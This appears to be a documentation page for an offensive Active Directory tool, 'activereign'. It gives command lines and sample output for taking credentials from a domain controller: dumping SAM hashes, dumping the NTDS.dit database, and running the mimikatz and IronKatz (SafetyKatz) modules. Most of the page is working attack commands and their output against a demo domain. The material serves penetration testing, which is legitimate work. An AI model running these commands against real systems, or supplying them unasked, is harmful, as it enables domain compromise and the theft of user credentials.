The following provides methods for extracting credentials from the target system:

### Extracted from SAM DB
```
$ activereign enum -u administrator -p password -d demo.local --sam dc01.demo.local
[*] Lockout Tracker             Using default lockout threshold: 3
[*] Enum Authentication         demo.local\administrator (Password: p****) (Hash: False)
[+] DC01.demo.local             192.168.1.24    ENUM             Windows Server 2008 R2 Standard 7601 Service Pack 1 x64(Domain: DEMO)   (Signing: True)  (SMBv1: True) (Adm!n) 
[+] DC01.demo.local             192.168.1.24    SAM HASH         Administrator:500:000000000000000000000000000:000000000000000000000000000:::
[+] DC01.demo.local             192.168.1.24    SAM HASH         Guest:501:000000000000000000000000000:000000000000000000000000000:::
[+] DC01.demo.local             192.168.1.24    SAM HASH         2 NTLM hashes added to the database    
```

### Dump NTDS.DIT file on Domain Controller
```
$ activereign enum -u administrator -p password -d demo.local --ntds dc01.demo.local
[*] Lockout Tracker             Using default lockout threshold: 3
[*] Enum Authentication         demo.local\administrator (Password: p****) (Hash: False)
[+] DC01.demo.local             192.168.1.24    ENUM             Windows Server 2008 R2 Standard 7601 Service Pack 1 x64(Domain: DEMO)   (Signing: True)  (SMBv1: True) (Adm!n) 
[*] DC01.demo.local             192.168.1.24    NTDS             Dumping NTDS.dit, this could take a minute             
[+] DC01.demo.local             192.168.1.24    NTDS             13 NTLM hashes and 1 clear text passwords collected    
[+] DC01.demo.local             192.168.1.24    NTDS             14 creds added to the database                         
[*] DC01.demo.local             192.168.1.24    NTDS             Hash files located at: /root/.ar3/workspaces/default/demo.local
```

### MimiKatz
```
$ activereign enum -u administrator -p password -d demo.local -M mimikatz dc01.demo.local
```

### IronKatz
Executes the [SafetyKatz](https://github.com/GhostPack/SafetyKatz) payload inside an Iron Python Engine. This payload was modified from [@byt3bl33d3r's](https://github.com/byt3bl33d3r) [SILENTTRINITY](https://github.com/byt3bl33d3r/SILENTTRINITY) and [OffensiveDLR](https://github.com/byt3bl33d3r/OffensiveDLR) research.
```
$ activereign enum -u administrator -p password -d demo.local -M ironkatz dc01.demo.local
```